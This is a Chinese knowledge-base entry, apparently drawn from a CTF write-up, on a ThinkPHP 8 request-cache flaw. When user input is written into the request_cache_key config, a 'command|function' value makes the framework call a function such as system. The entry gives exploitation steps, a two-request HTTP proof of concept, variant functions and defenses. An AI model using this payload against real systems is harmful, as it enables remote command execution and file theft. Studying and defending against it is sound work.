---
id: web-php-framework-thinkphp-request-cache-key-pipe-function-call
title: ThinkPHP 8 request_cache_key 含竖线时被拆成「键|函数名」并执行 $fun($key)：配置可控即任意 PHP 函数调用
type: scenario
domain: web
path: web/php/framework
technique: thinkphp-checkrequestcache-request-cache-key-pipe-function-call
tags:
- php
- thinkphp
- framework
- request-cache
- call-user-func
- rce
- config-injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1168
  verified_at: '2026-12-13T15:34:51+08:00'
  notes: 已对照原文全文与图片04-08核对：环境ThinkPHP V8.0.3（错误页），CheckRequestCache parseCacheKey 对含竖线的 request_cache_key 拆分后执行回调（图06/07），实际利用 isCache=cat /000f1ag.txt|system 回显 flag（图08）；dedup 与 WAF 写马、TP 反序列化等卡非同链。原文未给受影响版本区间，affected_versions 保持为空。未在本机复现。
url: /docs/web/php/framework/web-php-framework-thinkphp-request-cache-key-pipe-function-call/
draft: false
kb_aliases:
- ThinkPHP request_cache_key RCE
- CheckRequestCache parseCacheKey
- request_cache_key 竖线函数调用
- ThinkPHP 请求缓存任意函数
- $fun($key) 任意函数调用
---

## 一句话结论

ThinkPHP 8 的请求缓存中间件 `CheckRequestCache` 在解析 `request_cache_key` 配置时，若该值是字符串且包含 `|`，会把它拆成 `[$key, $fun]` 并执行 `$key = $fun($key)`；因此只要应用把用户可控值写入该项配置（例如控制器把请求参数原样回写 `config/route.php`），攻击者即可让 `$fun` 为 `system`、`$key` 为命令，通过一次普通 GET 实现任意 PHP 函数调用/命令执行。

## 原理

- ThinkPHP 8 的 `think\middleware\CheckRequestCache::handle()` 对 GET 请求读取 `$this->config['request_cache_key']`（来源为 `config/route.php` 的 `request_cache_key`），非 `false` 时交给 `parseCacheKey()` 解析：
  ```php
  if ($key instanceof Closure) {
      $key = call_user_func($key, $request);
  }
  ...
  if (true === $key) {
      $key = '__URL__';
  } elseif (str_contains($key, '|')) {
      [$key, $fun] = explode('|', $key);
  }
  ...
  if (isset($fun)) {
      $key = $fun($key);
  }
  ```
- 设计意图是允许配置 `'cacheKey|strtolower'` 这类字符串，把回调函数名写在竖线后对缓存键做加工；但 `$fun($key)` 没有任何白名单，等价于 `call_user_func($fun, $key)`，`system`/`exec`/`file_get_contents` 等任意函数都可被调用。
- 若应用层又把用户输入写入 `request_cache_key`，攻击者就同时控制了函数名和参数。示例控制器中 `index($isCache=false)` 用 `if($isCache == true)` 松比较接受任意非空字符串，然后 `$config['request_cache_key'] = $isCache;` 并 `file_put_contents(config/route.php, '<?php return '.var_export($config,true).';')`——字符串本身被 var_export 安全转义，但值原封不动进入配置，下一次请求由中间件解释执行。
- 为什么绕过了“配置写入只是字符串”的直觉：危险点不在 `var_export` 的代码注入，而在框架把这个字符串当作“回调函数名”去动态调用，字符串数据在另一个组件里变成了代码/命令。
- 松比较与缓存周期是两个容易忽略的细节：`$isCache == true` 让任意非空字符串进入写入分支；请求缓存有有效期，且首次请求只写配置，通常要再发一次（或多次刷新）才由中间件解析执行。

## 触发条件

- ThinkPHP 8（原文环境 8.0.3）且启用全局请求缓存中间件（`CheckRequestCache`）。
- 应用存在把用户可控输入写入 `request_cache_key` 配置的路径（直接赋值保存、后台配置项、路由文件可写等）。
- 攻击者能发出 GET 请求（`handle()` 只对 GET 生效）。
- 目标未禁用 `system` 等函数（`disable_functions` 未覆盖），或可改用 `file_get_contents`、`call_user_func` 等可用函数完成读取/外带。

## 利用步骤

1. 找到写配置的入口：本例为 `GET /?isCache=<payload>`，控制器把 payload 写入 `config/route.php` 的 `request_cache_key`。
2. 构造 payload：`<命令>|<函数名>`，如 `cat /flag.txt|system`。注意只能有一个 `|`，前半段是 `system` 的参数。
3. 第一次请求让配置生效（返回 `cache is enabled`）；再次请求同一路由触发 `parseCacheKey()`，执行 `system('cat /flag.txt')`，命令输出随响应回显。
4. 若响应被缓存，重复刷新直到拿到执行结果；可调小/绕过 `request_cache_expire` 或用不同 URL 触发不同缓存键。
5. 无回显时改用 `file_get_contents` 读取目标文件并通过缓存键/响应差异判断，或用 `exec`/反引号写入 Web 目录。

## PoC

```http
# 第一步：把 payload 写入 request_cache_key
GET /?isCache=cat%20/000f1ag.txt%7Csystem HTTP/1.1
Host: target

# 第二步：再次请求触发中间件解析并执行
GET /?isCache=cat%20/000f1ag.txt%7Csystem HTTP/1.1
Host: target
```

等价执行：

```php
$key = 'cat /000f1ag.txt';
$fun = 'system';
$key = $fun($key);   // system('cat /000f1ag.txt')
```

原文回显中 flag 与 `cache is enabled` 一起返回；未在本机复现，`|` 需按目标路由规则 URL 编码为 `%7C`。

## 变体与关联

- 若配置项允许写 Closure，则 `$key instanceof Closure` 分支会 `call_user_func($key, $request)`，同样可执行任意回调（需要能写入闭包，一般仅在 PHP 配置/代码可控时成立）。
- 函数名可换成 `passthru`/`exec`/`shell_exec`/`popen`，或用 `file_get_contents`/`readfile` 做无命令执行的文件读取；参数可配合命令绕过技巧。
- 与“框架配置驱动的动态调用”类问题同源：把用户数据写入框架回调/钩子配置（`call_user_func` 字段、filter、middleware 参数）时都可能形成任意调用。
- 该点依赖应用把输入写入配置，不是默认配置下的通用框架 RCE；评估真实目标时应先确认 `request_cache_key` 的可控性。

## 检测与防御

- 不要把请求参数写入 `request_cache_key`/路由配置；配置项使用固定值。
- 在 `parseCacheKey` 中对 `$fun` 做白名单（仅允许预期的键处理函数），禁止任意可调用名。
- 禁止 Web 进程写 `config/route.php`，部署时配置文件只读。
- 检测：`request_cache_key` 出现 `|`、`system`、`passthru` 等片段；同一路由短时间内大量 GET 且响应带命令输出；`runtime` 缓存键异常。
